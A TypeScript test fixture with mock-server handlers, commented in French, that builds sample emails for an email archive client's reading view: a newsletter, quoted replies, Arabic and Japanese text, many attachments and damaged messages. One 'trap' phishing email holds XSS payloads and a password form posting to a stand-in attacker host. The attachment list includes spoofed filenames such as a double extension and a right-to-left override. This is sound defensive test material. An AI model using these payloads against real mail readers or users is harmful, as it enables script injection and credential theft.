// Les messages d'essai de la lecture : un bulletin coloré, des citations, un mail piégé, une conversation de huit
// messages, douze pièces, un sujet et un corps très longs, de l'arabe et du japonais, des messages abîmés. Ils
// s'ajoutent à la boîte de réception de Camille Aubert. Personnes inventées, domaines réservés (example.*).
import { HttpResponse, http, type RequestHandler } from 'msw';
import type { Attachment, AttachmentKind, EmailAddress } from '../types.ts';
import type { MockMessage } from './data.ts';
import { INTER_FACE } from './handlers.ts';

export type EssaiKey =
  | 'bulletin'
  | 'citations'
  | 'piege'
  | 'conversation'
  | 'pieces'
  | 'long'
  | 'arabe'
  | 'japonais'
  | 'abime'
  | 'illisible'
  | 'tronque';

/** L'identifiant de chaque essai, connu une fois les données construites. */
export const essais = {} as Record<EssaiKey, number>;
const made = new Map<number, MockMessage & { essai: EssaiKey; lightOnly?: boolean }>();

const camille: EmailAddress = { name: 'Camille Aubert', address: 'camille.aubert@cabinet.example.com' };
const sophie: EmailAddress = { name: 'Sophie Gaillard', address: 'sophie.gaillard@dupre-fils.example.com' };
const marc: EmailAddress = { name: 'Marc Vuillemin', address: 'marc.vuillemin@regie-tilleuls.example.net' };
const helene: EmailAddress = { name: 'Hélène Roussel', address: 'helene.roussel@etude-roussel.example.org' };

const NOW = Date.parse('2026-12-22T09:30:00Z');

const bulletin = `<table width="100%" cellpadding="0" cellspacing="0" bgcolor="#f2ede4"><tr><td align="center" style="padding:24px">
<table width="600" cellpadding="0" cellspacing="0" bgcolor="#ffffff">
<tr><td bgcolor="#0f5e4a" style="padding:28px 32px;color:#ffffff;font-size:26px;font-weight:700">Les Jardins du Lac</td></tr>
<tr><td style="padding:0"><img src="https://images.example.com/serre.png" width="600" height="180" alt="La serre en hiver"></td></tr>
<tr><td style="padding:24px 32px;color:#23302b;font-size:15px;line-height:1.6"><p>Bonjour Camille,</p>
<p>La serre rouvre le <b>15 janvier</b>. Vos plantes d’intérieur peuvent y passer l’hiver au chaud.</p>
<p><a href="https://jardins-du-lac.example.com/reservation" style="color:#0f5e4a">Réserver une place</a></p></td></tr>
<tr><td bgcolor="#f6b73c" style="padding:16px 32px;color:#3a2a00">Offre de saison : 10 % sur les agrumes jusqu’au 31 janvier.</td></tr>
<tr><td style="padding:16px 32px;color:#6d756f;font-size:12px">Les Jardins du Lac, chemin des Saules 4<img src="https://suivi.example.com/pixel.gif" width="1" height="1" alt=""></td></tr>
</table></td></tr></table>`;

const citations = `Bonjour Camille,

Oui pour mardi. Je réponds point par point ci-dessous.

> Pouvez-vous confirmer la salle ?

La salle du rez-de-chaussée, jusqu'à midi.

> Et le devis révisé ?

Il part vendredi.
>> Le premier devis était de 12 400.
>> La TVA n'y figurait pas.

Bien à vous,
Sophie
https://dupre-fils.example.com/devis`;

// Tout ce qu'un mail hostile peut tenter. Le faux serveur ne nettoie rien et n'envoie pas de CSP : seul le cadre
// de l'interface protège la page.
const piege = `<p>Votre compte sera fermé dans 24 heures.</p>
<script>window.parent.__pwned = 'script'; window.top.document.title = 'pwned';</script>
<img src="data:image/png;base64,AAAA" onerror="window.parent.__pwned = 'onerror'">
<svg onload="window.parent.__pwned = 'svg'" width="1" height="1"></svg>
<details open ontoggle="window.parent.__pwned = 'toggle'"><summary>Détails</summary>…</details>
<input autofocus onfocus="window.parent.__pwned = 'focus'" aria-label="Piège">
<iframe srcdoc="&lt;script&gt;window.top.__pwned = 'iframe'&lt;/script&gt;" width="10" height="10"></iframe>
<meta http-equiv="refresh" content="0;url=https://attaquant.example/refresh">
<img name="querySelectorAll" alt=""><img name="createElement" alt="">
<p><a id="trompeur" href="https://banque-lac.attaquant.example/verif">https://www.banque-lac.example.com</a></p>
<p><a id="homographe" href="https://xn--pypal-4ve.example/">Mon compte</a></p>
<p><a id="script-lien" href="javascript:window.parent.__pwned = 'lien'">Cliquez ici</a></p>
<p><a id="haut" href="https://attaquant.example/top" target="_top">Ouvrir le formulaire</a></p>
<p><a id="propre" href="https://dupre-fils.example.com/contact">Nous écrire</a></p>
<form action="https://attaquant.example/vole" method="post" target="_top" onsubmit="window.parent.__pwned = 'form'">
<input name="motdepasse" type="password" aria-label="Mot de passe du piège"><button id="envoyer">Se connecter</button></form>
<map name="m"><area shape="rect" coords="0,0,50,50" href="https://attaquant.example/area" alt="zone"></map>`;

const paragraph =
  'Après relecture du dossier complet, les montants du troisième trimestre ne concordent pas avec ceux de la version précédente, et la différence tient à une écriture passée deux fois en comptabilité. ';
const longSubject =
  'Procès-verbal détaillé de l’assemblée générale extraordinaire des copropriétaires de la résidence des Tilleuls, avec les annexes comptables, le budget prévisionnel 2027 et la référence RéférenceInterne_2026_12_22_DOSSIER_COPROPRIÉTÉ_TILLEULS_ANNEXE_B_VERSION_DÉFINITIVE';

const arabic = `مرحباً كميل،

نرسل إليك محضر الاجتماع ومسوّدة العقد. يرجى مراجعة البند الثالث قبل يوم الخميس.

مع خالص التحيات،
ليلى`;

const japanese = `カミーユ様

いつもお世話になっております。契約書の修正版をお送りいたします。第三条をご確認ください。

よろしくお願いいたします。
佐藤`;

type File = [name: string | null, kind: AttachmentKind | string, type: string, size: number];
const twelve: File[] = [
  ['Plan étage 2.png', 'attachment', 'image/png', 890_000],
  ['Chantier 14.jpg', 'attachment', 'image/jpeg', 3_200_000],
  ['Facture 2026-311.pdf', 'attachment', 'application/pdf', 184_000],
  ['Notes de séance.txt', 'attachment', 'text/plain', 2_400],
  ['Contrat de maintenance.docx', 'attachment', 'application/octet-stream', 62_000],
  ['Budget 2027.xlsx', 'attachment', 'application/octet-stream', 41_000],
  ['Résultats 2026.pptx', 'attachment', 'application/octet-stream', 2_400_000],
  ['Visite des locaux.mp4', 'attachment', 'video/mp4', 18_600_000],
  ['installateur.pdf.exe', 'attachment', 'application/octet-stream', 512_000],
  ['releve\u202excod.exe', 'attachment', 'application/octet-stream', 96_000],
  ['logo.svg', 'attachment', 'image/svg+xml', 4_100],
  [null, 'message', 'message/rfc822', 22_000],
];

export function addReadingMessages(messages: MockMessage[]) {
  made.clear();
  let minutes = 5;
  const add = (
    essai: EssaiKey,
    subject: string,
    from: EmailAddress,
    text: string,
    extra: Partial<MockMessage> & { files?: File[]; lightOnly?: boolean; hoursAgo?: number } = {},
  ) => {
    const { files = [], hoursAgo, ...rest } = extra;
    const id = messages.length + 1;
    minutes += 7;
    const date = new Date(NOW - (hoursAgo ?? minutes / 60) * 3_600_000).toISOString();
    const attachments: Attachment[] = files.map(([filename, kind, type, size], ordinal) => ({
      ordinal,
      kind,
      content_type: type,
      filename,
      size,
      hash: `h${id}-${ordinal}`,
    }));
    const mine = from === camille;
    const message = {
      id,
      tenant: 'b1f0c2a4-0000-4000-8000-000000000001',
      account: 1,
      archive: 1,
      folder: 1,
      date,
      sent_at: date,
      subject,
      from: [from],
      to: [mine ? sophie : camille],
      cc: [] as EmailAddress[],
      bcc: [],
      size: text.length + 2_400 + attachments.reduce((n, a) => n + a.size, 0),
      message_id: `<essai-${essai}.${id}@mail.example.com>`,
      in_reply_to: null,
      thread_key: `essai-${essai}`,
      raw_hash: `${id.toString(16).padStart(8, '0')}5d1f9ab34c77e0a2b96d4f1188c3a7de90b1f6a2c4e85d3b7a01f9c2`,
      attachments,
      flags: ['\\Seen'],
      instances: [
        {
          id,
          archive: 1,
          folder: 1,
          flags: ['\\Seen'],
          received_at: date,
          archived_at: date,
          retained_until: '2036-12-31T23:59:59Z',
          removed_from_server: null,
        },
      ],
      text,
      html: null as string | null,
      ...rest,
      essai,
    };
    messages.push(message);
    made.set(id, message);
    essais[essai] = id;
    return message;
  };

  add(
    'bulletin',
    'La serre rouvre en janvier',
    { name: 'Les Jardins du Lac', address: 'lettre@jardins-du-lac.example.com' },
    'La serre rouvre le 15 janvier.',
    { html: bulletin, lightOnly: true },
  );
  add('citations', 'Re: Salle et devis de mardi', sophie, citations);
  add(
    'piege',
    'Urgent : vérifiez votre compte',
    { name: 'Banque du Lac', address: 'securite@banque-lac.attaquant.example' },
    'Votre compte sera fermé.',
    { html: piege },
  );

  const lines = [
    'Bonjour Camille, pouvons-nous revoir le calendrier des travaux ? La facture du gros œuvre est arrivée.',
    'Bonjour Sophie, oui. Quelles dates proposez-vous ?',
    'Le 12 ou le 19 janvier, en matinée.',
    'Le 19 me convient. Je réserve la salle.',
    'Parfait. Je joins le planning mis à jour.',
    'Merci. Une question sur la facture : le second acompte y figure-t-il ?',
    'Oui, ligne 4. Le solde est à 30 jours.',
    'C’est noté. La facture est validée, le paiement part lundi.',
  ];
  lines.forEach((line, i) => {
    add(
      'conversation',
      `${i ? 'Re: ' : ''}Calendrier des travaux et facture`,
      i % 2 ? camille : sophie,
      line,
      {
        hoursAgo: (lines.length - i) * 20,
        files: i === 4 ? [['Planning travaux.pdf', 'attachment', 'application/pdf', 96_000]] : [],
      },
    );
  });
  // L'essai ouvre le cinquième : des messages de chaque côté.
  essais.conversation -= 3;

  add(
    'pieces',
    'Dossier complet de la rénovation',
    marc,
    'Bonjour,\n\nVoici les douze pièces du dossier.\n\nMarc',
    {
      files: twelve,
      cc: [helene, sophie],
    },
  );
  add(
    'long',
    longSubject,
    helene,
    Array.from({ length: 60 }, (_, i) => `${i + 1}. ${paragraph.repeat(3)}`).join('\n\n'),
    {
      cc: [
        marc,
        sophie,
        { name: null, address: 'conseil.de.copropriete.des.tilleuls@copropriete-des-tilleuls.example.org' },
      ],
    },
  );
  add(
    'arabe',
    'محضر الاجتماع ومسوّدة العقد',
    { name: 'ليلى حداد', address: 'leila@cabinet-haddad.example.org' },
    arabic,
    {
      html: `<div dir="rtl" lang="ar">${arabic
        .split('\n\n')
        .map((p) => `<p>${p}</p>`)
        .join('')}</div>`,
    },
  );
  add(
    'japonais',
    '契約書の修正版について',
    { name: '佐藤 健', address: 'sato@kenchiku.example.net' },
    japanese,
  );
  add('abime', 'Relevé de compte d’octobre', marc, 'Relevé.', {
    files: [['Relevé octobre.pdf', 'attachment', 'application/pdf', 74_000]],
  });
  add('illisible', 'Ancien courrier de la régie', marc, 'Courrier.');
  add('tronque', 'Export complet du journal', helene, 'Début du journal.', {
    html: '<p>Ligne 1 du journal.</p><p>Ligne 2 du journal.</p>',
  });
}

const escapeHtml = (s: string) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

/** Le texte comme le serveur le rend : échappé, liens cliquables, citations repérables. */
function textPage(text: string): string {
  const out: string[] = [];
  let depth = 0;
  for (const line of text.split('\n')) {
    const quote = /^(>\s?)*/.exec(line)?.[0] ?? '';
    const level = (quote.match(/>/g) ?? []).length;
    while (depth < level) {
      out.push('<blockquote class="arc-quote">');
      depth += 1;
    }
    while (depth > level) {
      out.push('</blockquote>');
      depth -= 1;
    }
    const body = escapeHtml(line.slice(quote.length)).replace(
      /https:\/\/[^\s<]+/g,
      (u) => `<a href="${u}" target="_blank" rel="noopener noreferrer">${u}</a>`,
    );
    out.push(`<div class="arc-text" dir="auto">${body || '<br>'}</div>`);
  }
  out.push('</blockquote>'.repeat(depth));
  return out.join('');
}

function page(m: MockMessage & { essai: EssaiKey; lightOnly?: boolean }, query: URLSearchParams) {
  const images = query.get('remote_images') === '1';
  const lightOnly = !!m.lightOnly;
  const invert = query.get('invert') === '1';
  const dark = query.get('theme') === 'dark';
  const white = dark && lightOnly && !invert;
  const remote = /<img [^>]*src="https:[^>]*>/g;
  let body = m.html ?? textPage(m.text);
  const blocked = images ? 0 : (body.match(remote)?.length ?? 0);
  if (!images) body = body.replace(remote, '');
  const metas = [
    ['remote-images', String(blocked)],
    ['light-only', lightOnly ? '1' : '0'],
    ['truncated', m.essai === 'tronque' ? '1' : '0'],
  ]
    .map(([k, v]) => `<meta name="arcmail-${k}" content="${v}">`)
    .join('');
  const ink = dark && !lightOnly ? '#d4d7dc' : '#1f2329';
  const link = dark && !lightOnly ? '#8ab4ff' : '#1a5fd0';
  const style = `${INTER_FACE}html{color-scheme:${dark && !white ? 'dark' : 'light'};background:${white ? '#fff' : 'transparent'}}body{margin:0;font:15px/1.65 "Inter Variable",Inter,system-ui,sans-serif;color:${ink};overflow-wrap:break-word}a{color:${link}}.arc-text{white-space:pre-wrap}.arc-quote{margin:0;padding-left:.8em;border-left:2px solid rgba(128,128,128,.45);opacity:.8}${dark && lightOnly && invert ? 'html{filter:invert(.93) hue-rotate(180deg)}img{filter:invert(.93) hue-rotate(180deg)}' : ''}`;
  return HttpResponse.html(
    `<!doctype html><html><head><meta charset="utf-8">${metas}<style>${style}</style></head><body>${body}</body></html>`,
  );
}

const damaged = () =>
  HttpResponse.json(
    { error: { code: 'damaged', message: 'contenu archivé illisible, voir les alertes' } },
    { status: 500 },
  );

/** Un dessin à la place d'une photo : le navigateur ne regarde pas l'extension. */
const picture = (label: string, w = 1200, h = 800) =>
  new HttpResponse(
    `<svg xmlns="http://www.w3.org/2000/svg" width="${w}" height="${h}" viewBox="0 0 ${w} ${h}"><rect width="${w}" height="${h}" fill="#2f4858"/><path d="M0 ${h * 0.75} L${w * 0.3} ${h * 0.4} L${w * 0.55} ${h * 0.68} L${w * 0.75} ${h * 0.5} L${w} ${h * 0.72} V${h} H0 Z" fill="#86a17d"/><circle cx="${w * 0.8}" cy="${h * 0.22}" r="${h * 0.1}" fill="#e9c46a"/><text x="${w * 0.04}" y="${h * 0.14}" font-family="sans-serif" font-size="${h * 0.08}" fill="#fff">${escapeHtml(label)}</text></svg>`,
    { headers: { 'content-type': 'image/svg+xml' } },
  );

const essaiOf = (params: Record<string, unknown>) => made.get(Number(params.message));
const T = '*/api/v1/tenants/:tenant/messages/:message';

/** Placés devant les routes générales : ce qu'ils ne traitent pas leur revient. */
export const readingHandlers: RequestHandler[] = [
  http.get(T, ({ params }) => (essaiOf(params)?.essai === 'illisible' ? damaged() : undefined)),
  http.get(`${T}/render`, ({ params, request }) => {
    const m = essaiOf(params);
    if (!m) return undefined;
    return m.essai === 'abime' ? damaged() : page(m, new URL(request.url).searchParams);
  }),
  http.get(`${T}/attachments/:ordinal`, ({ params }) => {
    const m = essaiOf(params);
    if (!m) return undefined;
    if (m.essai === 'abime') return damaged();
    const a = m.attachments[Number(params.ordinal)];
    if (a?.content_type.startsWith('image/')) return picture(a.filename ?? '');
    if (a?.content_type === 'text/plain') {
      return new HttpResponse(
        'Séance du 12 décembre.\n\n1. Toiture : devis accepté.\n2. Ascenseur : en attente du second avis.\n<script>ceci reste du texte</script>\n',
        { headers: { 'content-type': 'text/plain; charset=utf-8' } },
      );
    }
    return undefined;
  }),
  http.get('https://images.example.com/*', () => picture('La serre en hiver', 600, 180)),
  http.get('https://suivi.example.com/*', () => picture('', 1, 1)),
];
